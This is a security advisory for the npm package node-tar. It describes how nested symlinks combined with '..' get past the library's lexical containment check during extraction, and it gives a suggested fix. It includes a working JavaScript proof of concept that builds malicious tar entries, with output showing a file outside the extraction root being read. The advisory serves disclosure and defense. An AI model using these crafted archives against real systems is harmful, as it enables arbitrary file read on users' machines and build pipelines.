---
id: "ghsa-mhqm-9wj8-w7r4"
title: "GHSA-mhqm-9wj8-w7r4: node-tar: Symlink containment bypass via nested symlink + '..' (lexical linkpath check)"
aliases:
  - "GHSA-mhqm-9wj8-w7r4"
  - "CVE-2026-140244"
order: 79738797
ghsa:
  id: "GHSA-mhqm-9wj8-w7r4"
  severity: "HIGH"
  published: "2026-12-02T01:10:55Z"
  modified: "2026-12-02T01:10:55Z"
  ecosystems:
    - "npm"
  packages:
    - "tar"
  cwes:
    - "CWE-22"
    - "CWE-59"
---

# GHSA-mhqm-9wj8-w7r4: node-tar: Symlink containment bypass via nested symlink + '..' (lexical linkpath check)

| Field | Value |
| --- | --- |
| Advisory | GHSA-mhqm-9wj8-w7r4 |
| Aliases | CVE-2026-140244 |
| GitHub severity | HIGH |
| CVSS_V4 | `CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:P/VC:L/VI:H/VA:L/SC:N/SI:N/SA:N` |
| Weaknesses | [CWE-22](https://cwe.mitre.org/data/definitions/22.html), [CWE-59](https://cwe.mitre.org/data/definitions/59.html) |
| Published | 2026-12-02T01:10:55Z |
| Modified | 2026-12-02T01:10:55Z |
| Reviewed by GitHub | 2026-12-02T01:10:55Z |
| Published by NVD | 2026-12-01T18:17:28Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| npm | tar | introduced 0, fixed 8.0.0 |  |

## Details

##### Summary

node-tar checks that a symlink's target stays inside `cwd`, but the check is lexical. It runs `path.resolve(dirname, linkpath)`, which collapses `..` without following symlinks. Entry 1 `s1 -> .` is accepted because its target is cwd. Entry 2 `s2 -> s1/../secret.txt` resolves lexically to `<cwd>/secret.txt` and is accepted too. On disk the kernel resolves `s1` to cwd first and then applies `..`, so `s2` points to `<cwd>/../secret.txt`, outside the extraction root. Repeating `s1/` climbs further. node-tar rejects the direct form (`../secret.txt` gives TAR_ENTRY_ERROR), so it treats outside-pointing symlinks as in scope. This bypasses the linkpath containment added for GHSA-8qq5-rm4j-mr97 and related advisories.

##### Affected

tar 7.5.22 (latest). `src/unpack.ts`, the `[STRIPABSOLUTEPATH]` normalize/startsWith('../') check and the `[SYMLINK]` path (`dist/esm/unpack.js` around lines 224-244 and 511-513).

##### Reproduction

tar 7.5.22, tar-stream 3.2.2, node 22, Docker with `--network none`. `secret.txt` sits next to the extraction dir.

```js
const tar = require('tar'), tarstream = require('tar-stream'), fs = require('fs'), path = require('path');
const base = process.argv[2]; const root = path.join(base,'root'); const ext = path.join(root,'ext');
fs.mkdirSync(root,{recursive:true}); fs.writeFileSync(path.join(root,'secret.txt'),'CANARY\n');
const ents = {
 direct: [{name:'evil',type:'symlink',linkname:'../secret.txt'}],
 dotdot_via_s1: [{name:'s1',type:'symlink',linkname:'.'},{name:'s2',type:'symlink',linkname:'s1/../secret.txt'}],
 hardlink_via_s1: [{name:'s1',type:'symlink',linkname:'.'},{name:'h',type:'link',linkname:'s1/../secret.txt'}],
 hardlink_abs: [{name:'h',type:'link',linkname:path.join(root,'secret.txt')}],
 file_through_link: [{name:'s1',type:'symlink',linkname:'.'},{name:'s2',type:'symlink',linkname:'s1/..'},{name:'s2/pwn.txt',type:'file',data:'X'}],
};
(async()=>{ for (const [k,es] of Object.entries(ents)) {
  fs.rmSync(ext,{recursive:true,force:true}); fs.rmSync(path.join(root,'pwn.txt'),{force:true}); fs.mkdirSync(ext,{recursive:true});
  const p = tarstream.pack(); for (const e of es) p.entry({name:e.name,type:e.type,linkname:e.linkname,mode:0o644}, e.data); p.finalize();
  const chunks=[]; for await (const c of p) chunks.push(c); fs.writeFileSync(path.join(base,'t.tar'), Buffer.concat(chunks));
  const warns=[]; try { await tar.x({file:path.join(base,'t.tar'), cwd:ext, onwarn:(c,m)=>warns.push(c)}); } catch(e){ warns.push('ERR '+e.message); }
  const ls = fs.readdirSync(ext).map(n=>{try{return n+(fs.lstatSync(path.join(ext,n)).isSymbolicLink()?'->'+fs.readlinkSync(path.join(ext,n)):'')}catch(e){return n}});
  let rd='-'; for (const n of ['evil','s2','h']) try { rd=n+':'+JSON.stringify(fs.readFileSync(path.join(ext,n),'utf8')); break;}catch(e){}
  console.log(k.padEnd(18), 'warn=',JSON.stringify(warns),'entries=',JSON.stringify(ls),'read=',rd,'pwn_outside=',fs.existsSync(path.join(root,'pwn.txt')));
}})();
```

```
direct             warn= ["TAR_ENTRY_ERROR"] entries= [] read= - pwn_outside= false
dotdot_via_s1      warn= [] entries= ["s1->.","s2->s1/../secret.txt"] read= s2:"CANARY\n" pwn_outside= false
hardlink_via_s1    warn= ["TAR_ENTRY_ERROR"] entries= ["s1->."] read= - pwn_outside= false
hardlink_abs       warn= ["TAR_ENTRY_INFO","TAR_ENTRY_ERROR"] entries= [] read= - pwn_outside= false
file_through_link  warn= ["TAR_ENTRY_ERROR"] entries= ["s1->.","s2->s1/.."] read= - pwn_outside= false
```

The direct form is rejected (control). The two-step form extracts with no warning, and reading `s2` returns the file outside the root.

##### Impact and limits

Hardlinks through `s1/..` and writes through `s2/` are still blocked. The result is a planted symlink pointing outside the extraction root. Anything that later reads, serves, copies or archives the extracted tree follows it, which gives arbitrary file read (for example package installers, build or CI systems, and archive previewers). Estimated CVSS 3.1 AV\:N/AC\:H/PR\:N/UI\:R/S\:U/C\:H/I\:N/A\:N (5.9).

##### Suggested fix

Validate the symlink target on the real filesystem. Walk its components with lstat (as ENSURE_NO_SYMLINK does for entry paths) and reject a `..` that follows a symlink component, or resolve the existing prefix with realpath before the containment check.

Reported by Zachariah Mithani (zachariah@aplosai.com).

## References

- WEB: <https://github.com/isaacs/node-tar/security/advisories/GHSA-mhqm-9wj8-w7r4>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-140244>
- WEB: <https://github.com/isaacs/node-tar/commit/23b368128b6cf7d4c26f2e302c0e4a82f70a6e3d>
- PACKAGE: <https://github.com/isaacs/node-tar>
- WEB: <https://github.com/isaacs/node-tar/releases/tag/v8.0.0>
